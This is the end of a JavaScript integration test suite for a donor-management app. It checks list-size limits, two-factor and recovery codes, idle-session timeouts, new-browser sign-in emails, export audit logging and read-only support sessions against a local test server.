    // /donors/counts on this org planned blind and hit the 10 s request limit (a 503, "n":0);
    // alone they passed. Analyse what the fixture wrote, as a real org's tables would be.
    await q(`ANALYZE donors`); await q(`ANALYZE gifts`);
    await q(`DELETE FROM users WHERE id='u_secure2_big'`).catch(() => {});
    await q(`INSERT INTO users (id,org_id,email,password_hash,name,role) VALUES ('u_secure2_big',$1,'admin@secure2-big.example.org',$2,'Big Admin','admin')`, [BIG, bcrypt.hashSync("loadtest1234", 10)]);
    const big = await login("admin@secure2-big.example.org");
    // SECURE-3 item 6: /donors/ids (the select-all for bulk actions) used to be
    // named here as answering up to 25,000 ids at once. It pages now, so it is
    // held to the same 500 as every other list. RED ON MAIN: 25,000.
    const BY_DESIGN = new Set([]);
    const inventory = require("./lib/routeInventoryFile").load().routes;   // ARCH-1: generated, not committed
    const gets = inventory.filter(r => r.method === "GET" && !r.path.includes(":") && !BY_DESIGN.has(r.path)
      && !/export|\.csv|download|pdf|zip|stream|oauth|callback|webhook|unsubscribe|^\/health|^\/admin\//i.test(r.path));
    const over = [];
    for (const r of gets) {
      let body;
      try { const res = await fetch(BASE + r.path, { headers: { Authorization: "Bearer " + big } }); if (!/json/.test(res.headers.get("content-type") || "")) continue; body = await res.json(); } catch { continue; }
      const walk = (v, p, d) => { if (d > 2 || !v) return; if (Array.isArray(v)) { if (v.length > 500) over.push(`${r.path} ${p || "[]"}=${v.length}`); return; } if (typeof v === "object") for (const k of Object.keys(v)) walk(v[k], p + "." + k, d + 1); };
      walk(body, "", 0);
    }
    ok(`no list route answers more than 500 rows on a 25,000-person org (${gets.length} routes asked)`, over.length === 0, over);
    const listed = await api("GET", "/donors", big), page = listed.body;
    ok("/donors with no limit answers its first page of 100 and the total", page && Array.isArray(page.donors) && page.donors.length === 100 && page.total === 25000,
      { status: listed.status, n: page && (page.donors || []).length, total: page && page.total, error: page && (page.error || page.message) });
  }

  console.log("\n§15 · two-factor: off takes an admin; required means required; a code works once");
  {
    const sha = v => crypto.createHash("sha256").update(v).digest("hex");
    const plantRecovery = async (uid, code) => q(`INSERT INTO mfa_recovery_codes (id,user_id,org_id,code_hash) VALUES ($1,$2,$3,$4)`,
      ["mrc_s2_" + crypto.randomBytes(4).toString("hex"), uid, ORG, sha(uid + ":" + code.replace(/[^a-z0-9]/g, ""))]);
    // Two-factor on (by email code) for both, with a planted recovery code each.
    await q(`UPDATE users SET mfa_enabled_at=NOW(), mfa_method='email', mfa_failed_count=0, mfa_locked_until=NULL WHERE id IN ($1,$2)`, [ADMIN, STAFF]);
    await plantRecovery(STAFF, "stfa-ffcd"); await plantRecovery(ADMIN, "admn-kfgh"); await plantRecovery(ADMIN, "admn-wxyz");
    const off = await api("POST", "/me/mfa/disable", staff, { code: "stfa-ffcd" });
    ok("staff cannot turn their own two-factor off: it takes an admin", off.status === 403 && /takes an admin/.test(off.body.message || ""), off.body);
    // A recovery code signs in once; the same code again fails.
    const signIn = code => fetch(BASE + "/auth/login", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ email: ADMIN_EMAIL, password: "loadtest1234", code }) }).then(async r => ({ status: r.status, body: await r.json() }));
    const first = await signIn("admn-kfgh"), again = await signIn("admn-kfgh");
    ok("a recovery code signs in once", first.status === 200 && !!first.body.token, first.status);
    ok("…and the same code a second time fails", again.status === 401 && again.body.error === "mfa_invalid", again.body);
    const adminOff = await api("POST", "/me/mfa/disable", first.body.token, { code: "admn-wxyz" });
    ok("an admin turns it off with a current code", adminOff.status === 200 && adminOff.body.enabled === false, adminOff.body);
    ok("…the person is emailed about it (or the answer says it could not be)", typeof adminOff.body.emailed === "boolean", adminOff.body);
    // The audit row is written as the answer finishes, so it may land a moment after.
    let logged = null;
    for (let i = 0; i < 30 && !logged; i++) {
      [logged] = await q(`SELECT 1 FROM fin_audit_log WHERE org_id=$1 AND entity_id=$2 AND action ILIKE '%two-factor turned off%' LIMIT 1`, [ORG, ADMIN]);
      if (!logged) await new Promise(r => setTimeout(r, 100));
    }
    ok("…and it is in the audit log", !!logged);
    // A required org: a person without two-factor gets a setup-only session.
    await q(`UPDATE users SET mfa_enabled_at=NULL, mfa_method=NULL WHERE id=$1`, [STAFF]);
    await q(`UPDATE orgs SET require_mfa=true WHERE id=$1`, [ORG]);
    const req2 = await fetch(BASE + "/auth/login", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ email: STAFF_EMAIL, password: "loadtest1234" }) }).then(r => r.json());
    const blocked = req2.token ? await api("GET", "/donors", req2.token) : { status: 0 };
    ok("a required org: sign-in without two-factor leads only to setup", req2.mfaSetupRequired === true && blocked.status === 403 && blocked.body.error === "mfa_setup_required", { req2: Object.keys(req2), blocked: blocked.status });
    await q(`UPDATE orgs SET require_mfa=false WHERE id=$1`, [ORG]);
    await q(`UPDATE users SET mfa_enabled_at=NULL, mfa_method=NULL WHERE id IN ($1,$2)`, [ADMIN, STAFF]);
    await q(`DELETE FROM mfa_recovery_codes WHERE user_id IN ($1,$2)`, [ADMIN, STAFF]);
  }

  console.log("\n§16 · a session with no activity for the org's idle minutes is signed out");
  {
    const lo = await api("PUT", "/org/security", admin, { idleMinutes: 14 });
    const hi = await api("PUT", "/org/security", admin, { idleMinutes: 481 });
    const odd = await api("PUT", "/org/security", admin, { idleMinutes: 30.5 });
    ok("an admin cannot set fewer than 15 minutes, more than 480, or part of a minute", lo.status === 400 && hi.status === 400 && odd.status === 400, [lo.status, hi.status, odd.status]);
    const set = await api("PUT", "/org/security", admin, { idleMinutes: 15 });
    ok("…and can set 15", set.status === 200 && set.body.idleMinutes === 15, set.body);
    const staffSet = await api("PUT", "/org/security", staff, { idleMinutes: 480 });
    ok("…a staff member cannot change it", staffSet.status === 403, staffSet.status);
    const tok = await login(STAFF_EMAIL);
    const sid = JSON.parse(Buffer.from(tok.split(".")[1], "base64url").toString()).sid;
    await q(`UPDATE user_sessions SET last_active_at = NOW() - INTERVAL '14 minutes' WHERE id=$1`, [sid]);
    const at14 = await api("GET", "/me/mfa", tok);
    ok("14 minutes idle at a 15-minute org: still signed in", at14.status === 200, at14.status);
    await q(`UPDATE user_sessions SET last_active_at = NOW() - INTERVAL '16 minutes' WHERE id=$1`, [sid]);
    const at16 = await api("GET", "/me/mfa", tok);
    ok("16 minutes idle: signed out, and told why (session_idle)", at16.status === 401 && at16.body.error === "session_idle", { status: at16.status, body: at16.body });
    const again = await api("GET", "/me/mfa", tok);
    ok("…and it stays signed out", again.status === 401, again.status);
    await q(`UPDATE orgs SET idle_minutes = 60 WHERE id=$1`, [ORG]).catch(() => {});
  }

  console.log("\n§17 · a sign-in from a new browser is told to the person, once");
  {
    const SINK = require("./helpers").SINK_PORT;
    const mails = [];
    const sinkSrv = http.createServer((req, res) => { let b = ""; req.on("data", c => b += c); req.on("end", () => {
      try { mails.push(JSON.parse(b)); } catch { /* not json */ }
      res.setHeader("Content-Type", "application/json"); res.end(JSON.stringify({ id: "sunk_" + mails.length })); }); });
    const bound = await new Promise(r => { sinkSrv.on("error", () => r(false)); sinkSrv.listen(SINK, () => r(true)); });
    ok("the mail sink is up", bound, SINK);
    await q(`DELETE FROM user_devices WHERE user_id=$1`, [STAFF]).catch(() => {});
    const signIn = deviceId => fetch(BASE + "/auth/login", { method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email: STAFF_EMAIL, password: "loadtest1234", deviceId }) }).then(r => r.json());
    const toStaff = () => mails.filter(m => (Array.isArray(m.to) ? m.to : [m.to]).includes(STAFF_EMAIL) && /New sign-in/.test(m.subject || ""));
    const settle = () => new Promise(r => setTimeout(r, 800));
    const A = "devA" + crypto.randomBytes(12).toString("hex"), B = "devB" + crypto.randomBytes(12).toString("hex");
    const first = await signIn(A); await settle();
    ok("the first sign-in ever is recorded without an email", !!first.token && toStaff().length === 0, { token: !!first.token, n: toStaff().length });
    await signIn(B); await settle();
    ok("a sign-in from a browser never seen sends exactly one email to the person", toStaff().length === 1, toStaff().map(m => m.subject));
    ok("…saying which browser, with a way to secure the account", /Not you\?/.test((toStaff()[0] || {}).html || "") && /subtab=signin/.test((toStaff()[0] || {}).html || ""), (toStaff()[0] || {}).subject);
    // FIX-118 item 6: the address was /settings, which is no page, so the one link a worried person presses opened "We couldn't
    // find that page." The link itself is the app's own address, and the old one (in every email already sent) goes on to it.
    const emailed = (((toStaff()[0] || {}).html || "").match(/<a href="([^"]+)"[^>]*>Secure your account</) || [])[1] || "";
    const link = emailed ? new URL(emailed.replace(/&amp;/g, "&")) : { pathname: "", search: "" };
    ok("…and its link is the app's own Sign-in settings", link.pathname + link.search === "/app/settings?section=preferences&subtab=signin", emailed);
    await signIn(B); await signIn(A); await settle();
    ok("the same browsers again send nothing more", toStaff().length === 1, toStaff().length);
    const [row] = await q(`SELECT device_hash FROM user_devices WHERE user_id=$1 LIMIT 1`, [STAFF]);
    ok("only a fingerprint of the browser id is kept", row && !row.device_hash.includes(A) && !row.device_hash.includes(B) && /^[0-9a-f]{64}$/.test(row.device_hash), row);
    await secureLinkLeg(["/app/settings", "/settings"].map(p => p + "?section=preferences&subtab=signin"), link.pathname + link.search);
    await new Promise(r => sinkSrv.close(r));
  }

  console.log("\n§18 · every export is in the audit log; a large staff export needs an admin");
  {
    const auditRows = since => q(`SELECT id, user_id, action, entity_type, record_count, summary, request_path FROM fin_audit_log
                                   WHERE org_id=$1 AND entity_type='export' AND created_at >= $2 ORDER BY created_at`, [ORG, since]);
    const waitRows = async (since, n) => { let r = []; for (let i = 0; i < 30; i++) { r = await auditRows(since); if (r.length >= n) break; await new Promise(z => setTimeout(z, 100)); } return r; };
    const csvGet = tok => fetch(`${BASE}/donors/export/csv`, { headers: { Authorization: "Bearer " + tok } });
    const [{ now: t0 }] = await q(`SELECT NOW() AS now`);
    const ex = await csvGet(admin);
    const text = await ex.text();
    // HONEST-7 item 3: a row is a CSV record; a line break inside a quoted cell (a mailing address) is part of its row
    const lines = require("../shared/numbers/exportFooting").csvRecordCount(text);
    const rows = await waitRows(t0, 1);
    ok("an admin's donor CSV is answered", ex.status === 200 && lines >= 1, { status: ex.status, lines });
    ok("…and writes exactly one audit row, by that admin", rows.length === 1 && rows[0].user_id === ADMIN && rows[0].action === "downloaded", rows);
    ok("…that says how many rows left", rows[0] && Number(rows[0].record_count) === lines && new RegExp(`${lines} rows?`).test(rows[0].summary || ""), rows[0]);
    const log = await api("GET", "/audit/log?entityType=export", admin);
    ok("Settings, Audit log, Exports: the row is there", log.status === 200 && (log.body.rows || []).some(r => rows[0] && r.id === rows[0].id), { status: log.status, n: (log.body.rows || []).length });

    // 1,001 more people, so the file is larger than 1,000.
    await q(`INSERT INTO donors (id,org_id,name,stage,total_giving,created_by,created_by_name)
             SELECT 'd_s2x_' || g, $1, 'Bulk Person ' || g, 'active', 0, 'system:test', 'test' FROM generate_series(1,1001) g`, [ORG]);
    const refused = await csvGet(staff);
    const rb = await refused.json().catch(() => ({}));
    ok("staff exporting more than 1,000 people is refused, in one sentence", refused.status === 403 && rb.error === "large_export_needs_admin"
      && /more than 1,000 people need an admin's OK/.test(rb.message || ""), { status: refused.status, body: rb });
    ok("…while an admin takes the same file", (await csvGet(admin)).status === 200);
    const allow = await api("PUT", "/org/security", admin, { allowStaffLargeExports: true });
    ok("an admin allows it in Settings", allow.status === 200 && allow.body.allowStaffLargeExports === true, allow.body);
    ok("…and then staff can take it", (await csvGet(staff)).status === 200);
    const staffOnly = await api("PUT", "/org/security", staff, { allowStaffLargeExports: false });
    ok("staff cannot change that setting", staffOnly.status === 403, staffOnly.status);
    await api("PUT", "/org/security", admin, { allowStaffLargeExports: false });
    await q(`DELETE FROM donors WHERE org_id=$1 AND id LIKE 'd_s2x_%'`, [ORG]);
  }

  console.log("\n§19 · open as support: read-only, one org, logged, and theirs to turn off");
  {
    const sup = await login(SUPER_EMAIL);
    const open = await api("POST", `/admin/orgs/${ORG}/support/open`, sup);
    ok("a super-admin opens the org as support (200, a token)", open.status === 200 && !!(open.body && open.body.token), { status: open.status, body: open.body });
    const st = open.body && open.body.token;
    const mine = await api("GET", `/donors/${DONOR}`, st);
    ok("…and reads that org's donor", mine.status === 200, mine.status);
    const theirs = await api("GET", "/donors/d_secure1_home", st);
    ok("…and never another org's, not even its own home org's", theirs.status === 404, theirs.status);
    const adminRoute = await api("GET", "/admin/orgs", st);
    ok("…and no super-admin route answers inside a support session", adminRoute.status === 403, adminRoute.status);
    const write = await api("POST", "/tasks", st, { title: "Call Imelda", donorId: DONOR, assignedTo: ADMIN });
    ok("a write from a read-only support session is refused (403) with a sentence",
      write.status === 403 && write.body.error === "support_read_only" && /read-only support session/.test(write.body.message || ""), { status: write.status, body: write.body });
    const [t0] = await q(`SELECT COUNT(*)::int AS n FROM tasks WHERE org_id=$1 AND title='Call Imelda'`, [ORG]);
    ok("…and nothing was written", t0.n === 0, t0);
    let act = null;
    for (let i = 0; i < 20 && !act; i++) {
      [act] = await q(`SELECT user_name, actor_kind, summary FROM fin_audit_log WHERE org_id=$1 AND summary LIKE 'Steward support viewed your account%' ORDER BY created_at DESC LIMIT 1`, [ORG]);
      if (!act) await new Promise(r => setTimeout(r, 100));
    }
    ok("the open is in the org's Activity: \"Steward support viewed your account, 10:14 AM\"",
      !!act && /^Steward support viewed your account, \d{1,2}:\d{2} (AM|PM)$/.test(act.summary) && act.actor_kind === "support" && act.user_name === "Steward support (Jonas)", act);
    const [leak] = await q(`SELECT COUNT(*)::int AS n FROM fin_audit_log WHERE org_id=$1 AND summary LIKE 'Steward support viewed your account%'`, [HOME]);
    ok("…and not in Steward's own", leak.n === 0, leak);
    const noConfirm = await api("POST", "/support-session/allow-changes", st, {});
    ok("allowing changes needs the second confirm (400 without it)", noConfirm.status === 400, noConfirm.status);
    const yes = await api("POST", "/support-session/allow-changes", st, { confirm: true });
    ok("…and with it, changes are allowed", yes.status === 200 && yes.body.support && yes.body.support.writable === true, yes.body);
    const write2 = await api("POST", "/tasks", st, { title: "Call Imelda", donorId: DONOR, assignedTo: ADMIN });
    ok("after the confirm a write lands", write2.status === 200 || write2.status === 201, { status: write2.status, body: write2.body });
    const [task] = await q(`SELECT created_by, created_by_name FROM tasks WHERE org_id=$1 AND title='Call Imelda'`, [ORG]);
    ok("…stamped as Steward support", !!task && task.created_by_name === "Steward support (Jonas)" && task.created_by === SUPER, task);
    // The audit row is written as the response finishes, so it is read until it lands.
    let aud = null;
    for (let i = 0; i < 20 && !aud; i++) {
      [aud] = await q(`SELECT user_name, actor_kind FROM fin_audit_log WHERE org_id=$1 AND request_path='/tasks' ORDER BY created_at DESC LIMIT 1`, [ORG]);
      if (!aud) await new Promise(r => setTimeout(r, 100));
    }
    ok("…and its audit row says it was support", !!aud && aud.actor_kind === "support" && aud.user_name === "Steward support (Jonas)", aud);
    const self = await api("PUT", "/support-access", st, { on: false });
    ok("support cannot turn the org's support access off or on itself", self.status === 403, self.status);
    const end = await api("POST", "/support-session/end", st, {});
    const after = await api("GET", `/donors/${DONOR}`, st);
    ok("ending the session ends the token (401)", end.status === 200 && after.status === 401, { end: end.status, after: after.status });

    const open2 = await api("POST", `/admin/orgs/${ORG}/support/open`, sup);
    const st2 = open2.body && open2.body.token;
    const off = await api("PUT", "/support-access", admin, { on: false });
    ok("the org's admin turns support access off in Settings", off.status === 200 && off.body.on === false, off.body);
    const dead = await api("GET", `/donors/${DONOR}`, st2);
    ok("…which ends a support session already open (401)", dead.status === 401, dead.status);
    const blocked = await api("POST", `/admin/orgs/${ORG}/support/open`, sup);
    ok("…and the super-admin cannot open it: \"Support access is off\"",
      blocked.status === 403 && blocked.body.error === "support_access_off" && /^Support access is off/.test(blocked.body.message || ""), { status: blocked.status, body: blocked.body });
    const byStaff = await api("PUT", "/support-access", staff, { on: true });
    ok("…and only an admin turns it back on", byStaff.status === 403, byStaff.status);
    const on = await api("PUT", "/support-access", admin, { on: true });
    ok("…which they can", on.status === 200 && on.body.on === true, on.body);
  }

  summary();
})().catch(e => { console.error(e); process.exit(1); });
